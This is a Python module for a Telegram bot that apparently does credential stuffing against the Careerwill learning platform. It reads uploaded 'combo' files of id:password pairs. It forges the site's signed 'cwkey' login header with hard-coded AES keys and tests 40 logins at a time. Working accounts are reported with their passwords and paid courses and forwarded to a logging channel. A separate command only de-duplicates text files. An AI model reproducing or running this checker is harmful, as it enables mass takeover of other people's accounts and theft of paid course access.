#!/usr/bin/env python3
# cw_checker.py — Same Working Logic, 100% Matching Appx Style

import os
import time
import json
import base64
import asyncio
import aiohttp
import pytz
from datetime import datetime
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from pyrogram import filters
from pyrogram.types import Message
from Extractor import app  # Aapki repo ke main instance se import
from config import PREMIUM_LOGS, join  # Config variables

# India Timezone Setup for exact Appx Style
india_timezone = pytz.timezone('Asia/Kolkata')
current_time = datetime.now(india_timezone)
time_new = current_time.strftime("%d-%m-%Y %I:%M %p")

# ───────── CONFIGURATION ─────────
CONCURRENT_LIMIT = 40  # Ek sath 40 accounts parallel check honge (Bina proxy ke liye best speed)

# =====================[ GENERATE CWKEY ]=====================
def generate_cwkey():
    KEY, IV = "E12K7l97Z7wCo3Gu", "mOk15J2m12qZ2tKI"
    t = int(time.time() * 1000)
    pt = f"{t}||crwillweb@4598"
    k, i = KEY.ljust(16, '0')[:16].encode(), IV.ljust(16, '0')[:16].encode()
    cipher = AES.new(k, AES.MODE_CBC, i)
    return base64.b64encode(cipher.encrypt(pad(pt.encode(), AES.block_size))).decode()

# =====================[ LOGIN ]=====================
async def cw_login(session, userid, password):
    url = "https://wbspec.crwilladmin.com/api/v1/login"
    headers = {
        "Host": "wbspec.crwilladmin.com", 
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:147.0) Gecko/20100101 Firefox/147.0", 
        "Content-Type": "application/json", 
        "cwkey": generate_cwkey(), 
        "Origin": "https://web.careerwill.com"
    }
    data = {"userid": userid, "pwd": password, "deviceIMEI": "abcd", "deviceModel": "ChromeCDM", "deviceType": "web", "deviceVersion": "34.0.0.0"}
    try:
        async with session.post(url, headers=headers, json=data, timeout=12) as r:
            if r.status != 200:
                return None
            result = await r.json()
        return result.get("data", {}).get("token")
    except:
        return None

# =====================[ GET ORDERS ]=====================
async def get_orders(session, token):
    url = "https://web.careerwill.com/_next/data/FCiSxaP6rQ0oJrjT9m1YR/orders.json?interface_id=1"
    headers = {"Cookie": f"interface=1; token={token};", "User-Agent": "Mozilla/5.0"}
    try:
        async with session.get(url, headers=headers, timeout=10) as resp:
            if resp.status != 200: 
                return []
            data = await resp.json()
        orders = []
        for order in data.get("pageProps", {}).get("orders", []):
            if order.get("availability") and "expired" not in order.get("availabilityMsg", "").lower():
                orders.append({"courseId": order["courseId"], "courseName": order["courseName"]})
        return orders
    except:
        return []

# =====================[ PROCESS SINGLE ACCOUNT ]=====================
async def process_account(sem, session, username, password, state, lock):
    async with sem:
        try:
            token = await cw_login(session, username, password)
            async with lock:
                state["checked"] += 1

            if not token:
                return

            orders = await get_orders(session, token)
            if not orders:
                return

            # Format same aapki desktop script jaisa
            local_lines = [
                f"🔐 Details : {username}*{password}",
                f"📚 Courses :"
            ]
            for idx, o in enumerate(orders, 1):
                local_lines.append(f"📖 {idx}. {o['courseName']} ({o['courseId']})")
            local_lines.extend(["", "-" * 60, ""])
            
            # Hit count updates thread safe
            async with lock:
                state["success"] += 1
                state["results"].append("\n".join(local_lines))
                    
        except Exception:
            pass


@app.on_message(filters.command(["clean"]))
async def clean_txt_command(app, message: Message):
    file_prompt = (
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "📄 <b>sᴇɴᴅ ᴛxᴛ ғɪʟᴇ ғᴏʀ ᴄʟᴇᴀɴɪɴɢ</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📝 <b>ᴡɪʟʟ ʙᴇ ʀᴇᴍᴏᴠᴇᴅ:</b>\n"
        "• Empty lines\n"
        "• Extra spaces\n"
        "• Exact duplicate lines\n\n"
        "━━━━━━━━━━━━━━━━━━━━━"
    )

    file_msg = await app.ask(message.chat.id, text=file_prompt)

    if not file_msg or not file_msg.document:
        return await message.reply_text(
            "❌ Please send a valid .txt document file!"
        )

    processing_msg = await message.reply_text(
        "⏳ <b>Cleaning TXT file...</b>"
    )

    file_path = await app.download_media(file_msg.document)

    try:
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            raw_lines = f.read().splitlines()

        seen = set()
        cleaned_lines = []

        for line in raw_lines:
            line = " ".join(line.split())

            if not line:
                continue

            if line in seen:
                continue

            seen.add(line)
            cleaned_lines.append(line)

        if not cleaned_lines:
            return await processing_msg.edit_text(
                "❌ <b>File empty hai!</b>"
            )

        # Original filename + _cleaned
        original_name = file_msg.document.file_name or "file.txt"

        if original_name.lower().endswith(".txt"):
            output_file = original_name[:-4] + "_cleaned.txt"
        else:
            output_file = original_name + "_cleaned.txt"

        with open(output_file, "w", encoding="utf-8") as f:
            f.write("\n".join(cleaned_lines) + "\n")

        removed = len(raw_lines) - len(cleaned_lines)

        caption = (
            "࿇ ══━━ 🧹 ᴛxᴛ ᴄʟᴇᴀɴᴇʀ ━━══ ࿇\n\n"
            f"📊 **ᴏʀɪɢɪɴᴀʟ ʟɪɴᴇs:** {len(raw_lines)}\n"
            f"✅ **ᴄʟᴇᴀɴ ʟɪɴᴇs:** {len(cleaned_lines)}\n"
            f"🗑️ **ʀᴇᴍᴏᴠᴇᴅ:** {removed}\n\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "📁 **Empty & duplicate lines removed.**"
        )

        await app.send_document(
            message.chat.id,
            document=output_file,
            caption=caption
        )

    finally:
        if os.path.exists(file_path):
            os.remove(file_path)

        if 'output_file' in locals() and os.path.exists(output_file):
            os.remove(output_file)

        try:
            await processing_msg.delete()
        except:
            pass

      

# =====================[ TG BOT COMMAND CONTROLLER ]=====================
@app.on_message(filters.command(["careerwill", "cwcheck"]))
async def cw_checker_command(app, message: Message):
    file_prompt = (
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "📄 <b>sᴇɴᴅ ᴄᴀʀᴇᴇʀᴡɪʟʟ ᴄᴏᴍʙᴏ ғɪʟᴇ</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📝 <b>ғɪʟᴇ ғᴏʀᴍᴀᴛ:</b>\n"
        "• <code>id:password</code>\n"
        "• <code>url:id:password</code>\n\n"
        "📌 <b>ᴇxᴀᴍᴘʟᴇ:</b>\n"
        "<code>9717880137:Jitender@1</code>\n\n"
        "━━━━━━━━━━━━━━━━━━━━━"
    )
    # Appx style file polling logic
    file_msg = await app.ask(message.chat.id, text=file_prompt)

    if not file_msg or not file_msg.document:
        return await message.reply_text("❌ Please send a valid .txt document file!")

    processing_msg = await message.reply_text("⏳ Processing file & filtering duplicates...")

    file_path = await app.download_media(file_msg.document)
    with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
        raw_lines = f.read().splitlines()

    if os.path.exists(file_path):
        os.remove(file_path)

    # Parsing + Auto Duplicate Remover Logic
    seen_accounts = set()
    accounts = []
    
    for line in raw_lines:
        line = line.strip()
        if not line:
            continue
        parts = line.rsplit(":", 2)
        if len(parts) < 3:
            continue
        
        username = parts[-2].strip()
        password = parts[-1].strip()
        
        # Check matching set tracker to avoid duplicated testing loops
        cred_pair = f"{username}:{password}"
        if cred_pair not in seen_accounts:
            seen_accounts.add(cred_pair)
            accounts.append((username, password))

    if not accounts:
        return await processing_msg.edit_text("❌ File is empty or formatted incorrectly!")

    total_accounts = len(accounts)
    await processing_msg.edit_text(
        f"✅ <b>Loaded {total_accounts} Unique Accounts!</b> (Duplicates Filtered)\n"
        f"⚡ Starting checker at extreme speed without proxies..."
    )

    # Tracker metrics object array map
    state = {
        "checked": 0,
        "success": 0,
        "results": []
    }
    lock = asyncio.Lock()
    sem = asyncio.Semaphore(CONCURRENT_LIMIT)
    start_time = time.time()

    # Appx style dynamic UI updating function (updates every 60 seconds)
    async def _progress_updater():
        while state["checked"] < total_accounts:
            await asyncio.sleep(60)
            checked = state["checked"]
            success = state["success"]
            elapsed = int(time.time() - start_time)
            mins, secs = divmod(elapsed, 60)
            try:
                await processing_msg.edit_text(
                    "🔄 <b>Checking Careerwill Combo...</b>\n\n"
                    f"📊 Total Unique: {total_accounts}\n"
                    f"✅ Checked: {checked}\n"
                    f"🎯 Hits Found: {success}\n\n"
                    f"⏱️ Elapsed Time: {mins}m {secs}s"
                )
            except:
                pass

    updater_task = asyncio.create_task(_progress_updater())

    # Session processing loop pools executor
    async with aiohttp.ClientSession() as session:
        tasks = [process_account(sem, session, u, p, state, lock) for u, p in accounts]
        await asyncio.gather(*tasks)

    updater_task.cancel()  # Progress bar close task loops execution

    success_count = state["success"]
    failed_count = state["checked"] - success_count

    if success_count > 0:
        output_file = f"CW_Hits_{datetime.now(india_timezone).strftime('%d%m%Y_%H%M%S')}.txt"

        with open(output_file, "w", encoding="utf-8") as f:
            f.write("\n".join(state["results"]))

        # Caption layout matching Appx layout criteria parameters mapping
        caption = (
            "࿇ ══━━ 🏦 ᴄᴡ ᴄʜᴇᴄᴋᴇʀ ᴄᴏᴍᴘʟᴇᴛᴇ ━━══ ࿇\n\n"
            f"🌀 **Aᴘᴘ Nᴀᴍᴇ** : Careerwill Bot\n"
            f"============================\n\n"
            f"📊 **ᴛᴏᴛᴀʟ ᴜɴɪǫᴜᴇ:** {total_accounts}\n"
            f"✅ **sᴜᴄᴄᴇss (ʜɪᴛs):** {success_count}\n"
            f"❌ **ғᴀɪʟᴇᴅ / ᴇxᴘɪʀᴇᴅ:** {failed_count}\n\n"
            f"🌐 **ᴊᴏɪɴ ᴜs:** {join}\n"
            f"📅 **ᴅᴀᴛᴇ:** {time_new}\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "📁 **File contains only premium successful logins.**\n"
            "🔰 ᴍᴀɪɴᴛᴀɪɴᴇᴅ ʙʏ @imxTaR"
        )

        try:
            # Send file to User Chat
            await app.send_document(message.chat.id, document=output_file, caption=caption)
            # Log requirement execution: PREMIUM_LOGS channel target delivery
            await app.send_document(PREMIUM_LOGS, document=output_file, caption=caption)
        except Exception as e:
            print(f"Error sending document execution mapping: {str(e)}")
        finally:
            if os.path.exists(output_file):
                os.remove(output_file)
    else:
        await message.reply_text(
            f"❌ <b>No successful logins found!</b>\n\n"
            f"📊 Total Unique Stack: {total_accounts}\n"
            f"❌ Failed: {failed_count}"
        )

    try:
        await processing_msg.delete()
    except:
        pass
